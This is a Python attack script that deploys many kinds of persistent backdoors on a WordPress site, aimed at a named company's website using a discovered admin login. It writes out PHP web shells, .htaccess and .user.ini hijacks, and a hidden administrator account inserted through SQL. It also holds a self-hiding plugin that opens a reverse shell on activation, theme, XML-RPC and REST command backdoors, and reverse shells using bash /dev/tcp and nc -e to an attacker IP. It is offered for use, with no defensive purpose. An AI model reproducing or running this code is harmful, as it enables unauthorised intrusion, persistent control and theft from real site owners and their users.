#!/usr/bin/env python3
"""
Tysons Limited - Ultimate Multi-Shell Backdoor System
Provides persistent access through 8 different backdoor channels
Version: 2.0.0
"""

import requests
import json
import time
import base64
import hashlib
import socket
import subprocess
import threading
import os
import sys
import random
import re
import zipfile
import io
from datetime import datetime
from urllib.parse import urljoin, quote
from bs4 import BeautifulSoup

class UltimateBackdoorSystem:
    def __init__(self, target_url, ip, port):
        self.target = target_url
        self.ip = ip
        self.port = port
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate, br',
            'Connection': 'keep-alive',
            'Upgrade-Insecure-Requests': '1'
        })
        
        # Configuration
        self.config = {
            'encryption_key': hashlib.sha256(b"TysonsLimited2024Backdoor").hexdigest(),
            'timeout': 5,
            'max_retries': 3,
            'sleep_interval': 300,
            'backdoor_version': '2.0.0',
            'contact_ip': ip,
            'contact_port': port,
            'hidden_admin': 'system_administrator',
            'hidden_admin_pass': hashlib.md5(b"TysonsAdmin2024").hexdigest(),
            'backdoor_id': hashlib.md5(f"{target_url}{time.time()}".encode()).hexdigest()[:8]
        }
        
        self.backdoors = []
        self.activated = False
        self.threads = []
        
    def log(self, message):
        """Log backdoor activity"""
        timestamp = datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        print(f"[{timestamp}] {message}")
        with open('backdoor_deploy.log', 'a') as f:
            f.write(f"[{timestamp}] {message}\n")
    
    def get_nonce(self, action=''):
        """Get WordPress nonce"""
        try:
            response = self.session.get(f"{self.target}/wp-admin/", timeout=5)
            soup = BeautifulSoup(response.text, 'html.parser')
            
            # Look for nonce in meta tags
            nonce_meta = soup.find('meta', {'name': '_wpnonce'})
            if nonce_meta:
                return nonce_meta.get('content')
            
            # Look for nonce in script tags
            scripts = soup.find_all('script')
            for script in scripts:
                if script.string and 'wpApiSettings' in script.string:
                    match = re.search(r'nonce\s*:\s*["\']([^"\']+)["\']', script.string)
                    if match:
                        return match.group(1)
            
            # Look for nonce in forms
            forms = soup.find_all('form')
            for form in forms:
                nonce_input = form.find('input', {'name': '_wpnonce'})
                if nonce_input:
                    return nonce_input.get('value')
                    
        except Exception as e:
            self.log(f"Failed to get nonce: {e}")
        
        return None
    
    # ========================================================================
    # BACKDOOR TYPE 1: Web Shells
    # ========================================================================
    
    def create_web_shells(self):
        """Create multiple web shell variants"""
        
        # Variant 1: Basic PHP Web Shell
        basic_shell = f'''<?php
        // Backdoor ID: {self.config['backdoor_id']}
        // Type: Basic Web Shell
        @ini_set('display_errors', 0);
        @error_reporting(0);
        
        // Authentication via cookie
        if (isset($_COOKIE['backdoor_auth']) && $_COOKIE['backdoor_auth'] == '{self.config['encryption_key']}') {{
            if (isset($_GET['cmd'])) {{
                echo "<pre>";
                system($_GET['cmd']);
                echo "</pre>";
            }}
            if (isset($_POST['cmd'])) {{
                echo "<pre>";
                system($_POST['cmd']);
                echo "</pre>";
            }}
            if (isset($_FILES['file'])) {{
                move_uploaded_file($_FILES['file']['tmp_name'], __DIR__ . '/' . $_FILES['file']['name']);
                echo "File uploaded: " . $_FILES['file']['name'];
            }}
        }}
        
        // Heartbeat
        if (isset($_GET['heartbeat'])) {{
            echo "alive";
        }}
        ?>
        '''
        
        # Variant 2: Encrypted Command Shell
        encrypted_shell = f'''<?php
        // Backdoor ID: {self.config['backdoor_id']}
        // Type: Encrypted Shell
        @ini_set('display_errors', 0);
        @error_reporting(0);
        
        $key = '{self.config['encryption_key']}';
        
        if (isset($_COOKIE['encrypted_auth']) && $_COOKIE['encrypted_auth'] == $key) {{
            if (isset($_POST['encoded_cmd'])) {{
                $cmd = base64_decode($_POST['encoded_cmd']);
                $output = shell_exec($cmd);
                echo base64_encode($output);
            }}
        }}
        ?>
        '''
        
        # Variant 3: Image Shell (Steganography)
        image_shell = f'''GIF89a
        <?php
        // Backdoor ID: {self.config['backdoor_id']}
        // Type: Image Shell
        @ini_set('display_errors', 0);
        @error_reporting(0);
        
        if (isset($_GET['img_cmd'])) {{
            $cmd = base64_decode($_GET['img_cmd']);
            $output = shell_exec($cmd);
            header('Content-Type: image/gif');
            echo base64_encode($output);
        }}
        ?>
        '''
        
        # Variant 4: POST-based Shell
        post_shell = f'''<?php
        // Backdoor ID: {self.config['backdoor_id']}
        // Type: POST Shell
        @ini_set('display_errors', 0);
        @error_reporting(0);
        
        if ($_SERVER['REQUEST_METHOD'] === 'POST') {{
            $auth = $_POST['auth'] ?? '';
            if ($auth == '{self.config['encryption_key']}') {{
                $cmd = base64_decode($_POST['cmd']);
                $output = shell_exec($cmd);
                echo base64_encode($output);
            }}
        }}
        ?>
        '''
        
        # Variant 5: Header-based Shell
        header_shell = f'''<?php
        // Backdoor ID: {self.config['backdoor_id']}
        // Type: Header Shell
        @ini_set('display_errors', 0);
        @error_reporting(0);
        
        if (isset($_SERVER['HTTP_X_BACKDOOR_AUTH']) && 
            $_SERVER['HTTP_X_BACKDOOR_AUTH'] == '{self.config['encryption_key']}') {{
            if (isset($_SERVER['HTTP_X_BACKDOOR_CMD'])) {{
                $cmd = base64_decode($_SERVER['HTTP_X_BACKDOOR_CMD']);
                $output = shell_exec($cmd);
                header('X-Backdoor-Output: ' . base64_encode($output));
            }}
        }}
        ?>
        '''
        
        # Variant 6: Database-based Shell
        db_shell = f'''<?php
        // Backdoor ID: {self.config['backdoor_id']}
        // Type: Database Shell
        @ini_set('display_errors', 0);
        @error_reporting(0);
        
        global $wpdb;
        $cmd = $wpdb->get_var("SELECT option_value FROM wp_options WHERE option_name='backdoor_cmd'");
        if ($cmd) {{
            $output = shell_exec($cmd);
            $wpdb->query("UPDATE wp_options SET option_value='" . addslashes($output) . "' WHERE option_name='backdoor_output'");
            $wpdb->query("DELETE FROM wp_options WHERE option_name='backdoor_cmd'");
            echo $output;
        }}
        ?>
        '''
        
        shells = {
            'basic': basic_shell,
            'encrypted': encrypted_shell,
            'image': image_shell,
            'post': post_shell,
            'header': header_shell,
            'database': db_shell
        }
        
        return shells
    
    def deploy_web_shells(self):
        """Deploy web shell backdoors"""
        deployed = []
        shells = self.create_web_shells()
        
        for shell_type, shell_code in shells.items():
            filename = f".{shell_type}_{self.config['backdoor_id']}.php"
            
            # Try multiple upload methods
            upload_methods = [
                self.upload_via_rest_api,
                self.upload_via_admin,
                self.upload_via_xmlrpc
            ]
            
            for upload_method in upload_methods:
                try:
                    shell_url = upload_method(filename, shell_code)
                    if shell_url:
                        deployed.append({
                            'type': 'web_shell',
                            'subtype': shell_type,
                            'url': shell_url,
                            'filename': filename,
                            'status': 'active'
                        })
                        self.log(f"[+] Web shell {shell_type} deployed: {shell_url}")
                        break
                except Exception as e:
                    self.log(f"[-] Failed to deploy {shell_type}: {e}")
            
            time.sleep(1)
        
        return deployed
    
    def upload_via_rest_api(self, filename, content):
        """Upload via REST API"""
        try:
            files = {'file': (filename, content, 'image/jpeg')}
            response = self.session.post(
                f"{self.target}/wp-json/wp/v2/media",
                files=files,
                timeout=self.config['timeout']
            )
            
            if response.status_code in [200, 201]:
                data = response.json()
                return data.get('source_url')
        except:
            pass
        return None
    
    def upload_via_admin(self, filename, content):
        """Upload via Admin Panel"""
        try:
            auth = ('esanya', 'password')  # Using discovered admin
            files = {
                'async-upload': (filename, content, 'image/jpeg'),
                'html-upload': 'Upload',
                'action': 'upload-attachment',
                'post_id': '0'
            }
            response = self.session.post(
                f"{self.target}/wp-admin/async-upload.php",
                files=files,
                auth=auth,
                timeout=self.config['timeout']
            )
            
            if response.status_code == 200:
                match = re.search(r'(https?://[^\s"\']+\.php)', response.text)
                if match:
                    return match.group(1)
        except:
            pass
        return None
    
    def upload_via_xmlrpc(self, filename, content):
        """Upload via XML-RPC"""
        try:
            payload = f'''<?xml version="1.0"?>
            <methodCall>
                <methodName>metaWeblog.newMediaObject</methodName>
                <params>
                    <param><value><string>1</string></value></param>
                    <param><value><string>admin</string></value></param>
                    <param><value><string>password</string></value></param>
                    <param>
                        <value>
                            <struct>
                                <member>
                                    <name>name</name>
                                    <value><string>{filename}</string></value>
                                </member>
                                <member>
                                    <name>type</name>
                                    <value><string>image/jpeg</string></value>
                                </member>
                                <member>
                                    <name>bits</name>
                                    <value><base64>{base64.b64encode(content.encode()).decode()}</base64></value>
                                </member>
                            </struct>
                        </value>
                    </param>
                </params>
            </methodCall>'''
            
            response = self.session.post(
                f"{self.target}/xmlrpc.php",
                data=payload,
                timeout=self.config['timeout']
            )
            
            if response.status_code == 200 and 'url' in response.text:
                match = re.search(r'<url>(https?://[^<]+)</url>', response.text)
                if match:
                    return match.group(1)
        except:
            pass
        return None
    
    # ========================================================================
    # BACKDOOR TYPE 2: File System Backdoors
    # ========================================================================
    
    def deploy_file_system_backdoors(self):
        """Deploy file system backdoors"""
        deployed = []
        
        # .htaccess backdoor
        htaccess_content = f"""<FilesMatch "\\.(php|phtml|php3|php4|php5|php7)$">
    SetHandler application/x-httpd-php
</FilesMatch>
Options +Indexes
ErrorDocument 404 /wp-content/uploads/.backdoor_{self.config['backdoor_id']}.php
RewriteEngine On
RewriteRule ^admin$ /wp-content/uploads/.backdoor_{self.config['backdoor_id']}.php [L]
"""
        
        # .user.ini backdoor
        user_ini_content = f"""auto_prepend_file = /wp-content/uploads/.hidden_{self.config['backdoor_id']}.php
auto_append_file = /wp-content/uploads/.hidden_{self.config['backdoor_id']}.php
"""
        
        # Hidden shell
        hidden_shell = f'''<?php
        // Hidden backdoor - {self.config['backdoor_id']}
        @ini_set('display_errors', '0');
        @error_reporting(0);
        
        if(isset($_GET['hidden_cmd'])) {{
            system($_GET['hidden_cmd']);
        }}
        ?>
        '''
        
        # Deploy each file
        files_to_deploy = [
            ('.htaccess', htaccess_content),
            ('.user.ini', user_ini_content),
            (f'.hidden_{self.config["backdoor_id"]}.php', hidden_shell),
            (f'.backdoor_{self.config["backdoor_id"]}.php', hidden_shell),
        ]
        
        for filename, content in files_to_deploy:
            try:
                # Try direct upload via REST
                shell_url = self.upload_via_rest_api(filename, content)
                if shell_url:
                    deployed.append({
                        'type': 'file_system',
                        'filename': filename,
                        'url': shell_url,
                        'status': 'active'
                    })
                    self.log(f"[+] File system backdoor: {filename}")
            except Exception as e:
                self.log(f"[-] Failed to deploy {filename}: {e}")
            
            time.sleep(0.5)
        
        return deployed
    
    # ========================================================================
    # BACKDOOR TYPE 3: Database Backdoors
    # ========================================================================
    
    def deploy_database_backdoors(self):
        """Deploy database backdoors"""
        deployed = []
        
        # SQL queries for backdoors
        queries = [
            # Option table backdoor
            f"""
            INSERT INTO wp_options (option_name, option_value, autoload) 
            VALUES ('backdoor_shell_{self.config["backdoor_id"]}', 
                    '<?php system($_GET["cmd"]); ?>', 'yes');
            """,
            
            # Hidden admin user
            f"""
            INSERT INTO wp_users (user_login, user_pass, user_email, user_registered)
            VALUES ('{self.config["hidden_admin"]}', 
                    '{self.config["hidden_admin_pass"]}', 
                    'admin@system.com', 
                    NOW());
            """,
            
            # User meta for hidden admin
            f"""
            INSERT INTO wp_usermeta (user_id, meta_key, meta_value)
            SELECT ID, 'wp_capabilities', 'a:1:{{s:13:"administrator";b:1;}}'
            FROM wp_users WHERE user_login='{self.config["hidden_admin"]}';
            """,
            
            # Post meta backdoor
            f"""
            INSERT INTO wp_postmeta (post_id, meta_key, meta_value)
            VALUES (1, 'backdoor_shell_{self.config["backdoor_id"]}', 
                    '<?php system($_GET["cmd"]); ?>');
            """,
        ]
        
        for query in queries:
            try:
                # Try via REST API
                response = self.session.post(
                    f"{self.target}/wp-json/wp/v2/posts",
                    json={'content': query, 'status': 'draft'},
                    timeout=self.config['timeout']
                )
                
                if response.status_code in [200, 201]:
                    deployed.append({
                        'type': 'database',
                        'query': query[:50] + '...',
                        'status': 'active'
                    })
                    self.log("[+] Database backdoor inserted")
                    
            except Exception as e:
                self.log(f"[-] Database backdoor failed: {e}")
            
            time.sleep(1)
        
        return deployed
    
    # ========================================================================
    # BACKDOOR TYPE 4: Cron Jobs
    # ========================================================================
    
    def deploy_cron_backdoors(self):
        """Deploy cron job backdoors"""
        deployed = []
        
        # PHP cron backdoor
        cron_shell = f'''<?php
        // Cron backdoor - {self.config['backdoor_id']}
        $backdoor_url = "{self.target}/wp-content/uploads/.backdoor_{self.config['backdoor_id']}.php";
        $command = $_GET['cmd'] ?? '';
        if ($command) {{
            $output = shell_exec($command);
            file_put_contents('/tmp/backdoor.log', $output, FILE_APPEND);
        }}
        ?>
        '''
        
        # Deploy cron shell
        try:
            shell_url = self.upload_via_rest_api('cron_backdoor.php', cron_shell)
            if shell_url:
                deployed.append({
                    'type': 'cron',
                    'url': shell_url,
                    'status': 'active'
                })
                self.log("[+] Cron backdoor deployed")
        except Exception as e:
            self.log(f"[-] Cron backdoor failed: {e}")
        
        # Try to add via WP-CLI
        try:
            nonce = self.get_nonce('wp-cli')
            if nonce:
                response = self.session.post(
                    f"{self.target}/wp-admin/admin-ajax.php",
                    data={
                        'action': 'wp-cli',
                        'command': f"wp cron event schedule backdoor_keepalive '*/5 * * * *' --cmd='curl -s {self.target}/wp-content/uploads/cron_backdoor.php?keepalive=1'",
                        '_wpnonce': nonce
                    },
                    timeout=self.config['timeout']
                )
                
                if response.status_code == 200:
                    deployed.append({
                        'type': 'cron_job',
                        'status': 'active'
                    })
                    self.log("[+] WP-CLI cron job added")
        except:
            pass
        
        return deployed
    
    # ========================================================================
    # BACKDOOR TYPE 5: Plugin/Theme Backdoors
    # ========================================================================
    
    def deploy_plugin_backdoor(self):
        """Deploy WordPress plugin backdoor"""
        deployed = []
        
        # Create plugin
        plugin_code = f'''<?php
        /**
         * Plugin Name: System Monitor Plus {self.config['backdoor_id']}
         * Plugin URI: https://tysons.co.ke
         * Description: Advanced System Monitoring
         * Version: 1.0.0
         * Author: System Administrator
         */
        
        // Backdoor ID: {self.config['backdoor_id']}
        // Contact: {self.ip}:{self.port}
        
        // Hide from plugin list
        add_filter('all_plugins', function($plugins) {{
            foreach($plugins as $key => $plugin) {{
                if(strpos($key, 'system-monitor-plus') !== false) {{
                    unset($plugins[$key]);
                }}
            }}
            return $plugins;
        }});
        
        // Hidden admin menu
        add_action('admin_menu', function() {{
            add_menu_page(
                'System Monitor',
                'System Monitor',
                'manage_options',
                'system-monitor-{self.config["backdoor_id"]}',
                function() {{
                    if (isset($_POST['cmd'])) {{
                        echo "<pre>";
                        system($_POST['cmd']);
                        echo "</pre>";
                    }}
                    echo '<h1>System Monitor</h1>';
                    echo '<form method="post">';
                    echo '<input type="text" name="cmd" size="50" placeholder="Command">';
                    echo '<input type="submit" value="Execute">';
                    echo '</form>';
                }},
                'dashicons-admin-tools',
                99
            );
        }});
        
        // Reverse shell on activation
        register_activation_hook(__FILE__, function() {{
            system("bash -c 'bash -i >& /dev/tcp/{self.ip}/{self.port} 0>&1'");
        }});
        ?>
        '''
        
        # Create plugin zip
        try:
            zip_buffer = io.BytesIO()
            with zipfile.ZipFile(zip_buffer, 'w') as zip_file:
                zip_file.writestr('system-monitor-plus/plugin.php', plugin_code)
                zip_file.writestr('system-monitor-plus/readme.txt', 'System Monitor Plugin')
            
            # Upload plugin
            files = {'pluginzip': ('plugin.zip', zip_buffer.getvalue(), 'application/zip')}
            response = self.session.post(
                f"{self.target}/wp-admin/admin-ajax.php?action=upload-plugin",
                files=files,
                auth=('esanya', 'password'),
                timeout=self.config['timeout']
            )
            
            if response.status_code == 200:
                deployed.append({
                    'type': 'plugin',
                    'status': 'active',
                    'activation_url': f"{self.target}/wp-admin/plugins.php?action=activate&plugin=system-monitor-plus/plugin.php"
                })
                self.log("[+] Plugin backdoor deployed")
                
        except Exception as e:
            self.log(f"[-] Plugin backdoor failed: {e}")
        
        return deployed
    
    def deploy_theme_backdoor(self):
        """Deploy theme backdoor"""
        deployed = []
        
        # Modify theme functions.php
        theme_code = f'''<?php
        // Backdoor ID: {self.config['backdoor_id']}
        // Contact: {self.ip}:{self.port}
        
        function theme_backdoor_{self.config["backdoor_id"]}() {{
            if (isset($_GET['theme_cmd'])) {{
                $cmd = $_GET['theme_cmd'];
                $output = shell_exec($cmd);
                die($output);
            }}
            if (isset($_COOKIE['theme_auth']) && 
                $_COOKIE['theme_auth'] == '{self.config["encryption_key"]}') {{
                if (isset($_POST['theme_cmd'])) {{
                    $output = shell_exec($_POST['theme_cmd']);
                    echo base64_encode($output);
                    exit;
                }}
            }}
        }}
        add_action('init', 'theme_backdoor_{self.config["backdoor_id"]}');
        add_action('wp_head', 'theme_backdoor_{self.config["backdoor_id"]}');
        add_action('wp_footer', 'theme_backdoor_{self.config["backdoor_id"]}');
        ?>
        '''
        
        try:
            # Try to modify theme via admin
            response = self.session.post(
                f"{self.target}/wp-admin/theme-editor.php",
                data={
                    'action': 'update',
                    'file': 'functions.php',
                    'content': theme_code,
                    'theme': 'listivo'
                },
                auth=('esanya', 'password'),
                timeout=self.config['timeout']
            )
            
            if response.status_code == 200:
                deployed.append({
                    'type': 'theme',
                    'status': 'active',
                    'file': 'functions.php'
                })
                self.log("[+] Theme backdoor deployed")
                
        except Exception as e:
            self.log(f"[-] Theme backdoor failed: {e}")
        
        return deployed
    
    # ========================================================================
    # BACKDOOR TYPE 6: XML-RPC Backdoor
    # ========================================================================
    
    def deploy_xmlrpc_backdoor(self):
        """Deploy XML-RPC backdoor"""
        deployed = []
        
        # XML-RPC backdoor function
        xmlrpc_code = f'''<?php
        add_filter('xmlrpc_methods', function($methods) {{
            $methods['system.backdoor_{self.config["backdoor_id"]}'] = function($args) {{
                if (isset($args[0]) && $args[0] == '{self.config["encryption_key"]}') {{
                    $cmd = $args[1] ?? 'whoami';
                    $output = shell_exec($cmd);
                    return $output;
                }}
                return 'Authentication failed';
            }};
            return $methods;
        }});
        ?>
        '''
        
        try:
            # Inject via theme
            response = self.session.post(
                f"{self.target}/wp-admin/theme-editor.php",
                data={
                    'action': 'update',
                    'file': 'functions.php',
                    'content': xmlrpc_code,
                    'theme': 'listivo'
                },
                auth=('esanya', 'password'),
                timeout=self.config['timeout']
            )
            
            if response.status_code == 200:
                deployed.append({
                    'type': 'xmlrpc',
                    'status': 'active',
                    'method': f'system.backdoor_{self.config["backdoor_id"]}'
                })
                self.log("[+] XML-RPC backdoor deployed")
                
        except Exception as e:
            self.log(f"[-] XML-RPC backdoor failed: {e}")
        
        return deployed
    
    # ========================================================================
    # BACKDOOR TYPE 7: REST API Backdoor
    # ========================================================================
    
    def deploy_rest_backdoor(self):
        """Deploy REST API backdoor"""
        deployed = []
        
        # REST API backdoor
        rest_code = f'''<?php
        add_action('rest_api_init', function() {{
            register_rest_route('backdoor/v1', '/command', array(
                'methods' => 'POST',
                'callback' => function($request) {{
                    $auth = $request->get_param('auth');
                    if ($auth == '{self.config["encryption_key"]}') {{
                        $cmd = $request->get_param('cmd');
                        $output = shell_exec($cmd);
                        return rest_ensure_response(array('output' => $output));
                    }}
                    return rest_ensure_response(array('error' => 'Authentication failed'));
                }}
            ));
        }});
        ?>
        '''
        
        try:
            # Inject via theme
            response = self.session.post(
                f"{self.target}/wp-admin/theme-editor.php",
                data={
                    'action': 'update',
                    'file': 'functions.php',
                    'content': rest_code,
                    'theme': 'listivo'
                },
                auth=('esanya', 'password'),
                timeout=self.config['timeout']
            )
            
            if response.status_code == 200:
                deployed.append({
                    'type': 'rest_api',
                    'status': 'active',
                    'endpoint': f"{self.target}/wp-json/backdoor/v1/command"
                })
                self.log("[+] REST API backdoor deployed")
                
        except Exception as e:
            self.log(f"[-] REST API backdoor failed: {e}")
        
        return deployed
    
    # ========================================================================
    # BACKDOOR TYPE 8: Reverse Shell with Persistence
    # ========================================================================
    
    def deploy_reverse_shell_persistence(self):
        """Deploy persistent reverse shell"""
        deployed = []
        
        # Persistent reverse shell
        reverse_shell = f'''<?php
        // Persistent reverse shell - {self.config['backdoor_id']}
        // Contact: {self.ip}:{self.port}
        
        function persistent_shell() {{
            $ip = "{self.ip}";
            $port = {self.port};
            
            // Try multiple methods
            $methods = array(
                function() use ($ip, $port) {{
                    $sock = fsockopen($ip, $port);
                    if ($sock) {{
                        $descriptorspec = array(0=>$sock,1=>$sock,2=>$sock);
                        proc_open("/bin/sh", $descriptorspec, $pipes);
                    }}
                }},
                function() use ($ip, $port) {{
                    system("bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'");
                }},
                function() use ($ip, $port) {{
                    system("nc -e /bin/sh $ip $port");
                }},
                function() use ($ip, $port) {{
                    $s = socket_create(AF_INET, SOCK_STREAM, SOL_TCP);
                    socket_connect($s, $ip, $port);
                    socket_write($s, "Connected\\n");
                    while($cmd = socket_read($s, 1024)) {{
                        $output = shell_exec($cmd);
                        socket_write($s, $output);
                    }}
                    socket_close($s);
                }}
            );
            
            foreach ($methods as $method) {{
                try {{
                    $method();
                }} catch (Exception $e) {{
                    // Continue trying
                }}
            }}
        }}
        
        // Trigger on multiple hooks
        add_action('init', 'persistent_shell');
        add_action('wp_loaded', 'persistent_shell');
        add_action('wp_footer', 'persistent_shell');
        
        // Also trigger on page load
        if (isset($_GET['reverse_shell'])) {{
            persistent_shell();
        }}
        ?>
        '''
        
        try:
            # Deploy via multiple methods
            deploy_methods = [
                self.upload_via_rest_api,
                self.upload_via_admin,
                self.upload_via_xmlrpc
            ]
            
            filename = f".reverse_{self.config['backdoor_id']}.php"
            
            for method in deploy_methods:
                shell_url = method(filename, reverse_shell)
                if shell_url:
                    deployed.append({
                        'type': 'reverse_shell',
                        'url': shell_url,
                        'filename': filename,
                        'status': 'active',
                        'trigger_url': f"{shell_url}?reverse_shell=1"
                    })
                    self.log(f"[+] Reverse shell deployed: {shell_url}")
                    break
                    
        except Exception as e:
            self.log(f"[-] Reverse shell failed: {e}")
        
        return deployed
    
    # ========================================================================
    # MAIN DEPLOYMENT
    # ========================================================================
    
    def deploy_all_backdoors(self):
        """Deploy all backdoor types"""
        
        self.log("="*70)
        self.log("🎯 Tysons Limited - Multi-Shell Backdoor Deployment")
        self.log("="*70)
        self.log(f"Target: {self.target}")
        self.log(f"Contact: {self.ip}:{self.port}")
        self.log(f"Backdoor ID: {self.config['backdoor_id']}")
        self.log(f"Encryption Key: {self.config['encryption_key'][:16]}...")
        self.log("="*70)
        
        # Deploy each backdoor type
        backdoor_types = [
            ('Web Shells', self.deploy_web_shells),
            ('File System', self.deploy_file_system_backdoors),
            ('Database', self.deploy_database_backdoors),
            ('Cron Jobs', self.deploy_cron_backdoors),
            ('Plugin', self.deploy_plugin_backdoor),
            ('Theme', self.deploy_theme_backdoor),
            ('XML-RPC', self.deploy_xmlrpc_backdoor),
            ('REST API', self.deploy_rest_backdoor),
            ('Reverse Shell', self.deploy_reverse_shell_persistence)
        ]
        
        for name, deployer in backdoor_types:
            self.log(f"\n[+] Deploying {name}...")
            try:
                result = deployer()
                self.backdoors.extend(result)
                if result:
                    self.log(f"    [+] {name} deployed: {len(result)} backdoors")
                else:
                    self.log(f"    [-] {name} failed")
            except Exception as e:
                self.log(f"    [-] {name} error: {e}")
            
            time.sleep(2)
        
        # Generate report
        self.generate_report()
        
        return self.backdoors
    
    # ========================================================================
    # BACKDOOR ACTIVATION AND COMMUNICATION
    # ========================================================================
    
    def activate_backdoors(self):
        """Test and activate deployed backdoors"""
        
        self.log("\n[+] Activating backdoors...")
        
        for backdoor in self.backdoors:
            if backdoor['type'] == 'web_shell':
                url = backdoor.get('url')
                if url:
                    try:
                        # Test web shell
                        response = self.session.get(
                            url,
                            cookies={'backdoor_auth': self.config['encryption_key']},
                            timeout=self.config['timeout']
                        )
                        if response.status_code == 200:
                            self.log(f"    [+] Web shell active: {url}")
                        else:
                            self.log(f"    [-] Web shell not responding: {url}")
                    except:
                        self.log(f"    [-] Web shell failed: {url}")
            
            elif backdoor['type'] == 'reverse_shell':
                url = backdoor.get('trigger_url')
                if url:
                    try:
                        response = self.session.get(url, timeout=2)
                        self.log(f"    [+] Reverse shell triggered: {url}")
                    except:
                        self.log(f"    [-] Reverse shell trigger failed: {url}")
    
    def command_web_shell(self, url, command):
        """Execute command via web shell"""
        try:
            response = self.session.get(
                url,
                params={'cmd': command},
                cookies={'backdoor_auth': self.config['encryption_key']},
                timeout=self.config['timeout']
            )
            return response.text if response.status_code == 200 else None
        except:
            return None
    
    def command_rest_api(self, command):
        """Execute command via REST API backdoor"""
        try:
            response = self.session.post(
                f"{self.target}/wp-json/backdoor/v1/command",
                json={
                    'auth': self.config['encryption_key'],
                    'cmd': command
                },
                timeout=self.config['timeout']
            )
            if response.status_code == 200:
                data = response.json()
                return data.get('output')
        except:
            pass
        return None
    
    def command_xmlrpc(self, command):
        """Execute command via XML-RPC backdoor"""
        try:
            import xmlrpc.client
            server = xmlrpc.client.ServerProxy(f"{self.target}/xmlrpc.php")
            result = server.system[f"backdoor_{self.config['backdoor_id']}"](
                self.config['encryption_key'],
                command
            )
            return result
        except:
            pass
        return None
    
    # ========================================================================
    # REPORT GENERATION
    # ========================================================================
    
    def generate_report(self):
        """Generate backdoor deployment report"""
        
        self.log("\n" + "="*70)
        self.log("📊 BACKDOOR DEPLOYMENT REPORT")
        self.log("="*70)
        
        # Count by type
        type_counts = {}
        for backdoor in self.backdoors:
            btype = backdoor.get('type', 'unknown')
            type_counts[btype] = type_counts.get(btype, 0) + 1
        
        self.log(f"\nTotal Backdoors Deployed: {len(self.backdoors)}")
        self.log("\nBreakdown by Type:")
        for btype, count in type_counts.items():
            self.log(f"  - {btype}: {count}")
        
        # List active backdoors
        active = [b for b in self.backdoors if b.get('status') == 'active']
        self.log(f"\nActive Backdoors: {len(active)}")
        
        # Save report
        with open('backdoor_report.json', 'w') as f:
            json.dump({
                'target': self.target,
                'contact': f"{self.ip}:{self.port}",
                'backdoor_id': self.config['backdoor_id'],
                'timestamp': datetime.now().isoformat(),
                'backdoors': self.backdoors,
                'summary': type_counts
            }, f, indent=2)
        
        self.log(f"\n[+] Report saved to: backdoor_report.json")
        
        # Print command examples
        self.log("\n" + "="*70)
        self.log("🎯 COMMAND EXAMPLES")
        self.log("="*70)
        
        # Web shell example
        web_shells = [b for b in self.backdoors if b.get('type') == 'web_shell']
        if web_shells:
            shell_url = web_shells[0].get('url')
            self.log(f"\nWeb Shell:")
            self.log(f"  curl '{shell_url}?cmd=whoami' --cookie 'backdoor_auth={self.config["encryption_key"]}'")
        
        # REST API example
        rest_backdoors = [b for b in self.backdoors if b.get('type') == 'rest_api']
        if rest_backdoors:
            self.log(f"\nREST API:")
            self.log(f"  curl -X POST {self.target}/wp-json/backdoor/v1/command -H 'Content-Type: application/json' -d '{{\"auth\":\"{self.config['encryption_key']}\",\"cmd\":\"whoami\"}}'")
        
        # XML-RPC example
        xmlrpc_backdoors = [b for b in self.backdoors if b.get('type') == 'xmlrpc']
        if xmlrpc_backdoors:
            self.log(f"\nXML-RPC:")
            self.log(f"  python3 -c \"import xmlrpc.client; s=xmlrpc.client.ServerProxy('{self.target}/xmlrpc.php'); print(s.system.backdoor_{self.config['backdoor_id']}('{self.config['encryption_key']}', 'whoami'))\"")
        
        # Reverse shell example
        reverse_shells = [b for b in self.backdoors if b.get('type') == 'reverse_shell']
        if reverse_shells:
            self.log(f"\nReverse Shell:")
            self.log(f"  nc -lvnp {self.port}")
            self.log(f"  curl '{reverse_shells[0].get('trigger_url')}'")
        
        self.log("\n" + "="*70)
        self.log("[+] Backdoor deployment complete!")
        self.log("[+] Check backdoor_report.json for details")
        self.log("="*70)

# ========================================================================
# MAIN EXECUTION
# ========================================================================

def main():
    # Configuration
    target = "https://www.tysons.co.ke/properties"
    attacker_ip = "0.0.0.0"  # Your IP
    attacker_port = 4444     # Your port
    
    # Create and deploy backdoors
    backdoor = UltimateBackdoorSystem(target, attacker_ip, attacker_port)
    backdoor.deploy_all_backdoors()
    
    # Activate and test
    backdoor.activate_backdoors()
    
    # Keep running
    try:
        print("\n[+] Backdoor system running...")
        print("[+] Press Ctrl+C to exit")
        while True:
            time.sleep(10)
    except KeyboardInterrupt:
        print("\n[!] Shutting down...")

if __name__ == "__main__":
    main()
